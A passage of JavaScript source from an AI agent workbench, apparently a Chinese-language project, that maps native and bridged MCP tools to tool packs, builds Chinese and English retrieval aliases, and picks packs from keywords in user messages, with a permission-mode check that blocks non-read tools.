  file_write: 'files_write', file_edit: 'files_write', file_delete: 'files_write', file_move: 'files_write', file_copy: 'files_write',
  // C4:检查点清单归 files_write 而不是 core / files_read —— 它回答的是「刚才那些写操作哪些能撤」,只有手里有写类工具时才有用,
  // 随写包一起装(写包本就按「修改/创建/删除…」意图装载,下面 classifyToolPacks 另补了撤销/回滚/检查点);放 core 会每回合常驻
  // 并泄给 Claude CLI 的 MCP 清单(CLI 自己有 Edit/Write),放 files_read 则读文件的回合白背一个用不上的 schema。
  checkpoint_list: 'files_write',
  dependency_inventory: 'code', code_review_scan: 'code', frontend_audit: 'code', claude_md_audit: 'code', docs_search: 'code', codebase_symbol_search: 'code', debug_hypothesis: 'code', data_profile: 'code',
  git_status: 'code', git_diff: 'code', git_log: 'code', git_commit: 'code',
  powershell_run: 'shell', script_run: 'shell', shell_start: 'shell', shell_send: 'shell', shell_poll: 'shell', shell_kill: 'shell', shell_list: 'shell',
  web_search: 'web', web_fetch: 'web', http_request: 'web', http_download: 'web', browser_open: 'web',
  desktop_screenshot: 'desktop', keyboard_send_keys: 'desktop', office_open: 'office',
  archive_zip: 'archive', archive_unzip: 'archive', spawn_agent: 'agents', orchestrate_agents: 'agents', wait_agents: 'agents', agent_result: 'agents', send_to_agent: 'agents', skill_read: 'skills',
  playbook_list: 'skills', playbook_read: 'skills', skill_list: 'skills', // 61 号文 C1:不进 PROVIDER_STARTER_TOOLS(起手工具影响前缀缓存),说到 Playbook/技能时 classifyToolPacks 带出
  mcp_list: 'integrations', mcp_resource: 'integrations', mcp_configure: 'integrations',
  // 116c: 管家工具族全部归 steward 包 —— 普通会话的 classifyToolPacks 永远不会路由到这个包
  // (四个 offer 面在包路由【之前】就按 isStewardToolName 拦掉了,包只是目录归属的一致性声明)。
  steward_self_status: 'steward', steward_threads_search: 'steward', steward_thread_status: 'steward',
  steward_thread_read: 'steward', steward_runs_status: 'steward', steward_inbox_read: 'steward',
  steward_usage: 'steward', steward_health: 'steward', steward_audit_tail: 'steward',
  steward_missions: 'steward',
  steward_skills: 'steward', steward_providers: 'steward', steward_playbooks: 'steward',
  steward_web_search: 'steward', steward_web_fetch: 'steward', steward_file_read: 'steward',
  steward_thread_artifact_read: 'steward',
  steward_notify: 'steward',
  steward_thread_new: 'steward', steward_thread_continue: 'steward', steward_thread_rename: 'steward',
  steward_thread_workspace: 'steward',
  steward_thread_permission: 'steward', steward_thread_note: 'steward', steward_thread_prioritize: 'steward',
  steward_decide: 'steward', steward_run_action: 'steward',
  steward_thread_stop: 'steward',                                            // 117m-A4
  steward_memory_write: 'steward', steward_memory_veto: 'steward', steward_memory_search: 'steward', steward_agreement: 'steward',
  steward_thread_memories: 'steward', steward_thread_memory_set: 'steward',
  steward_config_get: 'steward', steward_config_set: 'steward',              // 116-2e
  steward_playbook_draft: 'steward', steward_skill_toggle: 'steward', steward_quick_ask: 'steward',
  // 123-M2:定时任务六件同归 steward 包(与上面 27 个同一条理由 —— 包只是目录归属的一致性声明)。
  steward_schedule_create: 'steward', steward_schedule_list: 'steward', steward_schedule_pause: 'steward',
  steward_schedule_resume: 'steward', steward_schedule_run_now: 'steward', steward_schedule_delete: 'steward',
});

function toolPackForName(name, bridgedRoute) {
  if (NATIVE_TOOL_PACKS[name]) return NATIVE_TOOL_PACKS[name];
  const bridge = resolveBridge(bridgedRoute || {}, name);
  const raw = String(bridge ? bridge.toolName : name || '').toLowerCase();
  if (/(excel|spreadsheet|workbook|worksheet|word|docx|document|ppt|powerpoint|slide|pdf|chart_image)/.test(raw)) return 'office';
  if (/(screen|window|mouse|keyboard|click|clipboard|ocr|ui_|desktop|hotkey|type_text|scroll|drag)/.test(raw)) return 'desktop';
  if (/(archive|zip|unzip|compress|extract)/.test(raw)) return 'archive';
  if (/(search|fetch|http|url|browser|download|web)/.test(raw)) return 'web';
  if (/^memory_(save|read|list|delete)$/.test(raw)) return 'memory';
  if (/sequential_thinking/.test(raw)) return 'thinking';
  if (/(read|list|get_|find|inspect|status|info|diagnostic|wait_for_)/.test(raw)) return 'files_read';
  if (/(write|edit|delete|move|copy|create|save|upload)/.test(raw)) return 'files_write';
  return 'desktop'; // unknown external tools are conservative opt-in, never part of simple chat
}

// 20-T1: small, reviewable retrieval vocabulary for high-value native capabilities. This is deliberately
// not a second tool registry: tier/pack/schema remain sourced from their existing tables; these hints only
// bridge user language (especially Chinese) to a capability name. Unknown/bridged tools still receive
// deterministic fields derived from name, description and JSON Schema parameters.
const TOOL_RETRIEVAL_HINTS = Object.freeze({
  file_read: { capabilities: ['workspace.file.read', 'image.view', 'document.read', 'video.sample'], aliases: ['读取文件', '查看文件', '读文件', '读取图片', '查看图像', '看图', '视觉输入', '读取文档', '读取PDF', '视频抽帧', '看视频', '听音频', 'read workspace file', 'read image', 'view image', 'view image vision', 'vision', 'video frames', 'sample video', 'watch video', 'listen to audio'] },
  motion_build: { capabilities: ['motion.retarget', 'workspace.file.write'], aliases: ['视频姿态', '重定向', '骨骼动画', 'K动画', '参考动作', 'Blender', 'motion capture', 'Kimodo'] },
  hyperlink: { capabilities: ['toolbox.inspect'], aliases: ['HyperLink', 'rlink', '素材版本', '动作比较', '转写记录', '动作预检', 'Kimodo', 'motion audition', '动作预算', 'FBX', 'BVH', '动捕', 'UE Animation Sequence'] },
  hyperlink_select: { capabilities: ['toolbox.select'], aliases: ['选择版本', '选择候选', 'select candidate'] },
  motion_search: { capabilities: ['motion.search', 'workspace.file.read'], aliases: ['动作库', '动作检索', '复用动作', 'motion library'] },
  media_generate: { capabilities: ['video.generate', 'audio.generate', 'speech.synthesize', 'workspace.file.write'], aliases: ['生成视频', '文生视频', '参考视频', '建模参考', 'K动画', '生成音频', '语音合成', '音效', 'generate video', 'sound effects', 'text to speech'] },
  audio_inspect: { capabilities: ['audio.inspect', 'audio.loudness', 'audio.waveform'], aliases: ['音频验收', '音频分析', '响度', '削波', 'audio inspect', 'audio levels', 'LUFS'] },
  media_probe: { capabilities: ['media.dependencies.inspect'], aliases: ['依赖探测', '媒体工具链', 'ffmpeg', 'ffprobe', 'chrome', 'ffmpeg ffprobe chrome', 'media dependencies'] },
  code_check: { capabilities: ['code.syntax.check'], aliases: ['语法检查', '代码体检', '写盘前语法检查', 'syntax check', 'validate code'] },
  acceptance_report: { capabilities: ['verification.evidence.report'], aliases: ['验收回执', '证据卡', '验收清单', 'acceptance checklist', 'verification report'] },
  shell_start: { capabilities: ['shell.background.start'], aliases: ['后台任务', '后台运行', '长任务', '后台渲染', 'background shell', 'background job', 'render video background'] },
  shell_poll: { capabilities: ['shell.background.poll'], aliases: ['后台任务进度', '读取后台输出', 'poll background job'] },
  shell_kill: { capabilities: ['shell.background.cancel'], aliases: ['取消后台任务', '停止渲染', 'cancel background job'] },
  file_list: { capabilities: ['workspace.file.list'], aliases: ['列出目录', '查看目录', 'list directory'] },
  file_search: { capabilities: ['workspace.text.search'], aliases: ['搜索文件内容', '全文检索', 'search files'] },
  glob: { capabilities: ['workspace.path.glob'], aliases: ['按模式找文件', '文件通配符', 'find files by pattern'] },
  file_write: { capabilities: ['workspace.file.write'], aliases: ['写入文件', '创建文件', 'write file'] },
  file_edit: { capabilities: ['workspace.file.edit'], aliases: ['修改文件', '替换文本', 'edit file'] },
  file_delete: { capabilities: ['workspace.file.delete'], aliases: ['删除文件', '移除文件', 'delete file'] },
  file_move: { capabilities: ['workspace.file.move'], aliases: ['移动文件', '重命名文件', 'move file'] },
  file_copy: { capabilities: ['workspace.file.copy'], aliases: ['复制文件', '拷贝文件', 'copy file'] },
  codebase_symbol_search: { capabilities: ['code.symbol.definition', 'code.symbol.references'], aliases: ['查找符号定义', '查找代码引用', 'find definition references'] },
  docs_search: { capabilities: ['documentation.search'], aliases: ['搜索项目文档', '查文档', 'search documentation'] },
  git_status: { capabilities: ['git.status'], aliases: ['查看代码变更', '仓库状态', 'working tree status'] },
  git_diff: { capabilities: ['git.diff'], aliases: ['查看差异', '代码改动', 'show changes diff'] },
  powershell_run: { capabilities: ['shell.powershell.execute'], aliases: ['运行命令', '执行 powershell', 'run command'] },
  script_run: { capabilities: ['shell.script.execute'], aliases: ['运行脚本', '执行脚本', 'run script'] },
  web_search: { capabilities: ['web.search'], aliases: ['搜索互联网', '联网搜索', 'search the web'] },
  web_fetch: { capabilities: ['web.page.fetch'], aliases: ['抓取网页', '读取网页', 'fetch web page'] },
  http_request: { capabilities: ['network.http.request'], aliases: ['发送 http 请求', '调用接口', 'http api request'] },
  http_download: { capabilities: ['network.http.download', 'workspace.file.write'], aliases: ['下载文件', '从网址下载', 'download url to file'] },
  desktop_screenshot: { capabilities: ['desktop.screen.capture'], aliases: ['桌面截图', '屏幕截图', 'take screenshot'] },
  // 下面两件和桥接桌面服务器的 type_text/hotkey、browser_open 是同一件事;给中文叫法,中文检索时与桥接的同分、按原生优先排在前面。
  keyboard_send_keys: { capabilities: ['desktop.keyboard.send'], aliases: ['键盘输入', '发送按键', '按快捷键', 'send keystrokes'] },
  browser_open: { capabilities: ['browser.url.open'], aliases: ['打开网页', '浏览器打开', '打开网址', 'open url in browser'] },
  office_open: { capabilities: ['office.document.open'], aliases: ['打开办公文档', '打开 excel word ppt pdf', 'open office document'] },
  orchestrate_agents: { capabilities: ['agent.workflow.orchestrate'], aliases: ['编排多个代理', '多代理工作流', '子智能体', '子代理', '派子智能体', '分发任务', '并行任务', 'orchestrate agents', 'subagent', 'spawn agent', 'run tasks in parallel'] },
  wait_agents: { capabilities: ['agent.workflow.wait'], aliases: ['等待代理完成', '收代理结果', 'wait for agents'] },
  agent_result: { capabilities: ['agent.workflow.result'], aliases: ['读取代理产出全文', '代理结果', 'read agent result'] },
  skill_read: { capabilities: ['skill.instructions.read'], aliases: ['读取技能说明', '加载技能', 'read skill instructions'] },
  playbook_list: { capabilities: ['playbook.catalog.list'], aliases: ['列出预置流程', '有哪些流程模板', '查看 playbook 清单', 'list playbooks'] },
  playbook_read: { capabilities: ['playbook.steps.read'], aliases: ['读取预置流程步骤', '流程模板填参', '查看 playbook 步骤', 'read playbook steps'] },
  skill_list: { capabilities: ['skill.catalog.list'], aliases: ['列出可用技能', '有哪些技能', '查看技能清单', 'list installed skills'] },
  threads_search: { capabilities: ['chat.history.search'], aliases: ['上次聊天记录', '查找其他聊天', '搜索线程', 'previous chat', 'chat history search'] },
  threads_batch_propose: {capabilities:['chat.history.search'],aliases:['批量改名线程','批量删除线程','管理线程','rename threads','delete threads']},
  thread_read: { capabilities: ['chat.history.read'], aliases: ['读取聊天记录', '回读旧历史', '另一个线程', 'read chat history'] },
  workbench_memory_read: { capabilities: ['memory.read'], aliases: ['读取工作台记忆', '回忆信息', 'read memory'] },
  checkpoint_list: { capabilities: ['workspace.checkpoint.list'], aliases: ['查看检查点', '可撤销的修改', '哪些改动能撤销', '已撤销的修改', 'list checkpoints', 'what can be undone'] },
  observation_recall: { capabilities: ['context.observation.recall'], aliases: ['回读原始工具结果', '取回被省略的观察', 'recall reduced observation', 'restore tool result'] },
  workbench_memory_propose: { capabilities: ['memory.propose'], aliases: ['提议保存记忆', '记住经验', 'propose memory'] },
});
// 2026-10: 桥接(MCP)工具的中文检索词。桥接工具的名字和描述多是英文,模型用中文搜(「截图」「鼠标点击」「关闭窗口」)时
// 一个词都对不上 —— 实测内置桌面服务器 108 个工具,「截图」只搜出 set_clipboard_image,「鼠标点击」零命中。这两张表按【工具名里的
// 英文词】给中文说法,不按哪个服务器的清单逐个登记:别的 MCP 服务器里同名词的工具(browser_take_screenshot、list_tabs…)一样受益。
// 键是 normalizeToolSearchText 之后的词或词组(词组优先、最长匹配;单词再试去掉复数 s/es),值的第一项是主说法;认不出的词
// (for/on/at/take…)跳过。词组键只给中文语序或说法与逐词拼接对不上的少数工具。只喂 aliases,不碰 tier/pack/schema。
// 刻意不收 file/directory/folder:桥接服务器自带的 read_file/edit_file/delete_file 与原生 file_* 重复,原生的有工作区护栏、
// 不用代理,中文搜「删除文件」该排出原生的,不该把桥接的复本顶上去。
const BRIDGED_TOOL_NAME_TERMS = Object.freeze({
  // 屏幕 / 截图 / 识别
  screenshot: ['截图', '截屏', '屏幕截图', '截个图'], screen: ['屏幕'], region: ['区域'],
  monitor: ['显示器'], pixel: ['像素'], color: ['颜色'], dpi: ['缩放比例', '显示缩放'],
  'screen info': ['屏幕信息', '屏幕分辨率'], 'find on screen': ['屏幕找图', '在屏幕上找图'],
  observe: ['观察屏幕', '看屏幕', '屏幕快照'], ocr: ['文字识别', '识别文字'], language: ['语言'],
  template: ['模板', '找图'], vision: ['识图', '找图'],
  // 鼠标 / 键盘
  mouse: ['鼠标'], click: ['点击', '单击'], drag: ['拖拽', '拖动'], scroll: ['滚动', '滚轮'], position: ['位置', '坐标'],
  'mouse click': ['鼠标点击', '鼠标单击', '双击', '右键点击'],
  keyboard: ['键盘'], key: ['按键'], hotkey: ['快捷键', '组合键'], text: ['文字', '文本'],
  'type text': ['输入文字', '键盘输入', '打字', '输入文本'], 'key down': ['按住按键', '按住'], 'key up': ['松开按键', '松开'],
  // 窗口 / 程序 / 系统
  window: ['窗口'], topmost: ['置顶'], application: ['程序', '应用', '软件'], process: ['进程'], command: ['命令'],
  system: ['系统'], environment: ['环境'], variable: ['变量'], notification: ['通知'], notify: ['提醒'],
  'message box': ['消息框', '弹窗', '对话框'], sound: ['声音'], beep: ['蜂鸣', '提示音'], wait: ['等待'],
  // 剪贴板
  clipboard: ['剪贴板', '粘贴板'], 'set clipboard': ['复制到剪贴板', '写入剪贴板', '设置剪贴板'],
  // 浏览器 / 网页
  browser: ['浏览器', '网页'], page: ['页面'], tab: ['标签页'], navigate: ['导航', '后退', '前进', '刷新'],
  element: ['元素'], js: ['脚本'], url: ['网址'], fetch: ['抓取网页', '网页抓取', '请求网址'],
  // 办公文档 / 图片
  document: ['文档'], excel: ['表格', '电子表格', '工作簿'], chart: ['图表'], beautify: ['美化', '排版'],
  pdf: ['pdf', 'pdf文档'], pptx: ['ppt', '幻灯片', '演示文稿'], ppt: ['ppt', '幻灯片', '演示文稿'], image: ['图片', '图像'],
  // 录制 / 批量 / 记忆 / 杂项
  record: ['录制'], macro: ['宏'], batch: ['批量'], verify: ['验证', '确认'], memory: ['记忆'],
  sequential: ['逐步'], thinking: ['思考', '推理'], diagnostics: ['诊断', '自检'], audit: ['审计日志', '审计'],
  safety: ['安全'], version: ['版本'], ui: ['控件', '界面'],
  'ui step': ['操作控件', '点按钮', '按下按钮', '填输入框'],
  unreal: ['虚幻', '虚幻引擎', '虚幻编辑器'], 'unreal do': ['虚幻试玩', '操作虚幻', '虚幻里按键'], 'unreal look': ['虚幻日志', '看虚幻', '虚幻画面'],
});
// 通用动词与修饰词:只跟上表的词拼成整句,自己撑不起别名(否则「删除」会成为 delete_file 的整句别名,任何带「删除」的查询都加分)。
const BRIDGED_TOOL_NAME_MODIFIERS = Object.freeze({
  get: ['获取', '读取'], set: ['设置', '写入'], list: ['列出', '列表'], read: ['读取', '查看'], write: ['写入', '生成', '创建'],
  edit: ['修改', '编辑'], copy: ['复制'], move: ['移动'], delete: ['删除'], save: ['保存'], open: ['打开'],
  close: ['关闭'], show: ['显示', '弹出'], find: ['查找', '定位'], run: ['运行', '执行'], execute: ['执行'],
  start: ['开始'], stop: ['停止'], switch: ['切换'], launch: ['启动', '打开'], kill: ['结束', '杀掉'], play: ['播放'],
  capture: ['截取', '捕获'],   // capture_screen → 截取屏幕;packet_capture / capture_audio 不该叫「截图」
  press: ['按下'], type: ['输入'], input: ['输入'], focus: ['切换到', '激活'], resize: ['调整大小', '缩放'],
  minimize: ['最小化'], maximize: ['最大化'], active: ['活动', '当前'], idle: ['空闲', '就绪'], attention: ['注意'],
  inspect: ['检查', '结构'], invoke: ['操作', '触发'], act: ['操作'], action: ['操作'],
  info: ['信息'], status: ['状态'],
});
const BRIDGED_TOOL_NAME_TERM_MAX_WORDS = 3;
// 桥接工具名 → 中文别名。逐词查表后按「第 k 个说法」齐步拼成整句(mouse_click → 鼠标点击 / 鼠标单击 / 双击…),最多 4 句:
// 每个说法至少在一句里出现,整句又能吃到 v1 的整句/精确别名分。名字里一个 BRIDGED_TOOL_NAME_TERMS 的词都没有就不给别名(修前口径)。
function bridgedToolAliases(toolName) {
  const words = normalizeToolSearchText(toolName).split(' ').filter(Boolean);
  const own = (table, k) => Object.prototype.hasOwnProperty.call(table, k);
  const units = []; let anchored = false;
  for (let i = 0; i < words.length;) {
    let terms = null; let used = 1;
    for (let n = Math.min(BRIDGED_TOOL_NAME_TERM_MAX_WORDS, words.length - i); n >= 2 && !terms; n--) {
      const key = words.slice(i, i + n).join(' ');
      if (own(BRIDGED_TOOL_NAME_TERMS, key)) { terms = BRIDGED_TOOL_NAME_TERMS[key]; used = n; anchored = true; }
    }
    const w = words[i];
    const stems = [w, w.replace(/es$/, ''), w.replace(/s$/, '')].filter(Boolean);
    if (!terms) { const k = stems.find(s => own(BRIDGED_TOOL_NAME_TERMS, s)); if (k) { terms = BRIDGED_TOOL_NAME_TERMS[k]; anchored = true; } }
    if (!terms) { const k = stems.find(s => own(BRIDGED_TOOL_NAME_MODIFIERS, s)); if (k) terms = BRIDGED_TOOL_NAME_MODIFIERS[k]; }
    if (terms) units.push(terms);
    i += used;
  }
  if (!anchored) return [];
  const width = Math.min(4, Math.max(...units.map(u => u.length)));
  const out = new Set();
  for (let k = 0; k < width; k++) out.add(units.map(u => u[Math.min(k, u.length - 1)]).join(''));
  return [...out];
}
const RUNTIME_TELEMETRY_KEY = crypto.randomBytes(32); // process-scoped HMAC key; raw queries/errors are never logged

function normalizeToolSearchText(value) {
  return String(value == null ? '' : value).normalize('NFKC')
    .replace(/([a-z0-9])([A-Z])/g, '$1 $2').toLowerCase().replace(/[_./\\:-]+/g, ' ').replace(/\s+/g, ' ').trim();
}

function tokenizeToolSearchText(value) {
  const normalized = normalizeToolSearchText(value);
  const out = new Set(normalized.split(/[^\p{L}\p{N}]+/u).filter(Boolean));
  // Chinese has no whitespace boundaries in most queries/descriptions. Add bounded 2/3-grams while keeping
  // Latin words intact; this makes 「查找符号引用」 match 「查找代码引用」 without an embedding runtime.
  for (const segment of normalized.match(/[\p{Script=Han}]{2,}/gu) || []) {
    out.add(segment);
    for (const n of [2, 3]) for (let i = 0; i + n <= segment.length; i++) out.add(segment.slice(i, i + n));
  }
  // 中英混写不留空格(「读取pdf」「做个ppt」「写excel」)时整串是一个词,里面的英文词单独再记一份。
  for (const part of normalized.split(/[^\p{L}\p{N}]+|\p{Script=Han}+/u)) if (part) out.add(part);
  return [...out].filter(t => t.length > 1 || /^\d+$/.test(t));
}

function toolSchemaSearchText(schema) {
  const out = []; const seen = new Set();
  const walk = (node, depth) => {
    if (!node || typeof node !== 'object' || depth > 4 || seen.has(node)) return;
    seen.add(node);
    if (typeof node.title === 'string') out.push(node.title);
    if (typeof node.description === 'string') out.push(node.description.slice(0, 160));
    if (node.properties && typeof node.properties === 'object') {
      for (const [key, child] of Object.entries(node.properties)) { out.push(key); walk(child, depth + 1); }
    }
    if (node.items) walk(node.items, depth + 1);
  };
  walk(schema, 0);
  return out.join(' ').slice(0, 1200);
}

// bridgedToolName:桥接工具去掉服务器前缀的名字(bridge.toolName);给了才按 BRIDGED_TOOL_NAME_TERMS 补中文别名。
function retrievalHintForTool(name, pack, bridgedToolName) {
  const exact = TOOL_RETRIEVAL_HINTS[name] || {};
  const nameWords = normalizeToolSearchText(name).split(' ').filter(Boolean);
  return {
    capabilities: [...new Set([...(exact.capabilities || []), `${pack}.${nameWords.join('.')}`])],
    aliases: [...new Set([...(exact.aliases || []), ...(bridgedToolName ? bridgedToolAliases(bridgedToolName) : [])])],
  };
}

// Which enabled components a message calls: by the words of their registration, else by the built-in ones (03d).
function componentsCalled(message, config) {
  const text = String(message || '');
  return enabledToolboxComponents(config).filter(c => c.kind === 'mcp' && (c.words?.triggers ? ComponentWords.calls(c.words.triggers, text) : !!ComponentWords.builtin[c.id]?.calls?.(text)));
}
// Names of component tools that are in the table from the first turn. Only what is in the catalog, and only tools of the
// component itself: a name of somebody else's tool brings nothing.
function componentFirstTools(message, catalog, bridgedRoute, config) {
  const text = String(message || ''), bridged = new Set(catalog.filter(x => x.bridged).map(x => x.name)), out = [], own = new Set();
  for (const c of enabledToolboxComponents(config || {})) {
    if (c.kind !== 'mcp' || !c.words?.triggers) continue;
    own.add(c.id);
    const tools = new Set(ComponentWords.first(c.words.triggers, text));
    if (tools.size) for (const name of bridged) { const route = bridgedRoute?.[name]; if (route?.toolbox === c.id && tools.has(route.toolName)) out.push(name); }
  }
  for (const [id, words] of Object.entries(ComponentWords.builtin)) {
    if (own.has(id)) continue;
    const named = tool => bridgedToolFunctionName(sanitizeServerId('toolbox-' + id), tool);
    out.push(...words.first(text, tool => bridged.has(named(tool))).map(named).filter(name => bridged.has(name)));
  }
  return out;
}

// config 可选:给了才判「启用了能产生 HyperLink 回执的 Toolbox 组件」(读一次 2s 缓存的组件登记);不给就只按这句话分包。
function classifyToolPacks(message, attachments, config) {
  const s = String(message || '').toLowerCase();
  const packs = new Set(['core']);
  const add = (...xs) => xs.forEach(x => packs.add(x));
  if (Array.isArray(attachments) && attachments.length) add('files_read');
  if (/(图片|图像|照片|扫描件|看图|文档|image|photo|scan\b)/i.test(s)) add('files_read');
  if (/(文件|目录|路径|源码|代码|项目|repo|repository|file|folder|directory|source|workspace|read|读取|查看|搜索|查找|分析|审查)/i.test(s)) add('files_read');
  // 点名一个文件(计划.md、费用.csv)就是要读写它,不必另外说出「文件」二字。Node.js 这类产品名不算。
  if (/(?<!\b(?:node|vue|next|nuxt|react|three|express|angular|nest|chart|d3|p5|backbone|ember|alpine|moment|jquery|lodash|tailwind|socket|discord))\.(?:md|txt|csv|tsv|json|jsonl|ya?ml|toml|ini|xml|html?|css|scss|m?js|cjs|jsx|tsx?|py|ps1|bat|cmd|sh|sql|log|srt|vtt)(?!\w|[./]\w)/i.test(s.replace(/\bhttps?:\/\/\S+/g, ' '))) add('files_read', 'files_write');
  // 「把 X 改成 Y / 存成文件」也要能写:给不出编辑工具,模型就用命令行改,那些改动撤不回来。
  if (/(把.{1,30}(?:改成|换成|替换成|改为)|(?:保存|存)(?:成|为|到|进)|另存|重命名|新建.{0,8}(?:文件|文档|目录|文件夹))/i.test(s)) add('files_read', 'files_write');
  // 2026-10:泛化的动词(修改/编辑/更新/写入/创建/删除…)只带文件读写,不再顺带 code 包。code 包(git/依赖/审查/符号检索等
  // 12 个工具、约 2.3K token)本机 4 天 0 次使用,却被「file_edit」里的 edit、「更新」这类词带进来;而会话工具表只增不减,
  // 带进来就跟着整个会话。只有明确的代码意图(实现/修复/重构,或下一条的代码词)才装 code。
  if (/(实现|修改|编辑|写入|创建|删除|移动|复制|修复|重构|更新|落盘|撤销|回滚|检查点|implement|modify|edit|write|create|delete|move|copy|fix|refactor|update|undo|rollback|checkpoint)/i.test(s)) add('files_read', 'files_write');
  if (/(实现|修复|重构|implement|fix|refactor)/i.test(s)) add('code');
  // 「编码」多指「编码能力」或字符编码、「测试」多指「测一下」,都不再单独算代码意图(「测试」仍带 shell:跑测试要命令行);
  // 明确的「单测 / 单元测试」照旧算。
  if (/(代码|编程|bug|单测|单元测试|构建|依赖|git|commit|push|pull request|typescript|javascript|python|java|rust|go\b|npm|pnpm|yarn|编译)/i.test(s)) add('files_read', 'code');
  if (/(运行|执行|后台|跑(?:起来|着|一下|一遍|一次|完|个)|命令|终端|shell|powershell|脚本|测试|构建|安装|启动|重启|部署|run|execute|command|terminal|script|test|build|install|start|restart|deploy|background)/i.test(s)) add('shell');
  // 2026-10:补实时信息类说法(行情/走势/股/汇率/天气/新闻…)。修前「查一下美股这周与下周的走势」只分到 core,
  // 整个会话 36 次联网全绕 tool_invoke_read 代理(web 包 schema 合计不到 1K token)。
  if (/(联网|网页|网站|搜索网络|查新闻|新闻|最新|行情|走势|股价|股市|美股|港股|a股|汇率|天气|热搜|票房|url|https?:|web|internet|online|search the web|fetch)/i.test(s)) add('web');
  if (/(excel|word|powerpoint|pptx?|docx?|pdf|表格|电子表格|工作簿|幻灯片|演示文稿|文档排版)/i.test(s)) add('office', 'files_read', 'files_write');
  if (/(截图|桌面|窗口|鼠标|键盘|点击|屏幕|ocr|screenshot|desktop|window|mouse|keyboard|click)/i.test(s)) add('desktop');
  if (/(压缩|解压|zip|archive|unzip)/i.test(s)) add('archive', 'files_read', 'files_write');
  if (/(子代理|多代理|工作流|并行|agent|orchestrat|delegate)/i.test(s)) add('agents');
  // 61 号文 C1:Playbook / 预置流程 / 流程模板 / 操作流程 也带 skills 包(playbook_list / playbook_read / skill_list 住在那里)。
  if (/(技能|skill|playbook|预置流程|预置操作|流程模板|模板流程|操作流程)/i.test(s)) add('skills');
  if (/(mcp|连接器|工具配置|浏览器目标|browser target|connector|tool config)/i.test(s)) add('integrations');
  // 「偏好 / preference」不再单独装 memory 包:记下一条偏好用的是 core 里的 workbench_memory_propose,memory 包是关系边 /
  // 修订 / 撤销这几件维护工具;修前「这两家模型谁更强…偏好」这类话题词就把它带进来、跟着整个会话。
  if (/(上次|接着|另一个线程|其他聊天|其它聊天|聊天记录|对话历史|previous chat|another thread|chat history|continue.*thread)/i.test(s)) add('memory');
  if (/(记住|记忆|以后别忘|修订记忆|更正记忆|过时|关系边|remember|memorize|memory|memories|recall|outdated|supersede|contradict)/i.test(s)) add('memory');
  if (/(思考|推理|分析|对比|决策|规划|方案|权衡|think|reason|analy|compare|decide|plan|strateg)/i.test(s)) add('thinking');
  // 3.1 Ruyi HyperLink:说到 HyperLink 项目 / rlink / 项目时间轴 / 选候选时装 hyperlink 包;启用了 Kimodo、ASR shim 或动作参考组件时
  // 随文件读写一起装(与修前放在文件包里时一致)。默认安装的普通文件回合不带(tool-schema-budget N8-C)。
  // Wording alone must name HyperLink itself: bare "hyperlink" is an ordinary HTML/Office word, "rlink" sits inside
  // routerLink/userLink, and 时间轴 is also a UI component. Anchor on the product name, its record nouns, or rlink as a word.
  if (/(\bruyi[\s_-]*hyperlink\b|如意\s*hyperlink|\bhyperlink\s*(?:记录|任务|作业|回执|项目|时间轴|素材|版本|字幕|选择|候选)|\bhyperlink\s*(?:receipts?|records?|jobs?|runs?|timeline|project|assets?|selection|tracks?)\b|\bhyperlink\s*\{\s*["']?action["']?\s*:|\bhyperlink_select\b|\brlink\b|项目时间轴|素材版本|动作比较|转写记录|选择候选|\bselect\s+candidate\b(?!\s+from\b))/i.test(s)) add('hyperlink');
  if (config && (packs.has('files_read') || packs.has('files_write')) && hyperlinkComponentEnabled(config)) add('hyperlink');
  if (config && componentsCalled(message, config).some(c => RuyiHyperLink.takesPart(c))) add('hyperlink');
  return [...packs];
}

function buildToolCatalog(tools, bridgedRoute, config) {
  return (tools || []).map(t => {
    const fn = t && t.function || {};
    const bridge = resolveBridge(bridgedRoute || {}, fn.name);
    const pack = toolPackForName(fn.name, bridgedRoute);
    const hint = retrievalHintForTool(fn.name, pack, bridge ? bridge.toolName : '');
    return {
      name: fn.name || '', pack,
      tier: bridge ? bridgedToolTier(bridge, config) : nativeToolTier(fn.name),
      bridged: !!bridge,
      description: String(fn.description || '').replace(/\s+/g, ' ').slice(0, 220), tool: t,
      capabilities: hint.capabilities, aliases: hint.aliases,
      parameterText: toolSchemaSearchText(fn.parameters),
    };
  }).filter(x => x.name);
}

function legacyToolCatalogSearch(catalog, query, limit, nameBoost) {
  const words = String(query || '').toLowerCase().split(/[^\p{L}\p{N}_-]+/u).filter(Boolean);
  const scored = (catalog || []).map(x => {
    const hay = `${x.name} ${x.pack} ${x.description}`.toLowerCase();
    const score = words.reduce((n, w) => n + (hay.includes(w) ? (x.name.toLowerCase().includes(w) ? nameBoost : 1) : 0), 0);
    return { x, score };
  }).filter(r => !words.length || r.score > 0).sort((a, b) => b.score - a.score || a.x.name.localeCompare(b.x.name)).slice(0, limit);
  const matches = scored.map(({ x }) => ({ name: x.name, pack: x.pack, tier: x.tier, description: x.description }));
  return { ok: true, query: String(query || ''), matches, packs: packDescriptionsFor(matches) };
}
// tool_search 结果只带【命中条目所在的那几个包】的说明。修前每次都附整张 15 个包的表:实测一次检索结果 3302 B 里它占 1049 B,
// 一个会话检索几次就重复几次。整张表归 list_tools(它本来就是「不知道搜什么时先看目录」的入口)。
function packDescriptionsFor(matches) {
  const out = {};
  for (const m of Array.isArray(matches) ? matches : []) {
    const p = m && m.pack;
    if (p && !out[p] && Object.prototype.hasOwnProperty.call(TOOL_PACK_DESCRIPTIONS, p)) out[p] = TOOL_PACK_DESCRIPTIONS[p];
  }
  return out;
}

function runtimeToolBlockedReason(item, config) {
  const mode = config && config.permissionMode;
  if ((mode === 'plan' || mode === 'dontAsk') && item && item.tier !== 'read') return `permission mode '${mode}' blocks ${item.tier}-tier execution`;
  return '';
}

// 21-E5 (metaToolHintsV1): 紧凑调用提示 —— 只加字段,不改排序/内容。requiredArgs 只取必填参数名与基础
// 类型(有界 ≤4,不回传完整 schema);callHint 告诉模型「direct 直调 / tool_invoke_* 代理 / tool_load 先加载」;
// state=blocked 携带不泄漏敏感信息的原因码(复用 searchToolCatalog 的 blockedReason 文本)。
function buildCallHint(item, loadedNames, config, blockedReason) {
  if (!item) return {};
  const name = String(item.name || '');
  const loaded = !!(loadedNames && loadedNames.has(name));
  const fn = item.tool && item.tool.function;
  const params = fn && fn.parameters;
  const props = (params && params.properties && typeof params.properties === 'object') ? params.properties : {};
  const required = Array.isArray(params && params.required) ? params.required.filter(k => props[k]).slice(0, 4) : [];
  const argTypes = {};
  for (const k of required) {
    const p = props[k] || {};
    if (typeof p.type === 'string') argTypes[k] = p.type;
    else if (Array.isArray(p.enum) && p.enum.length) argTypes[k] = 'enum';
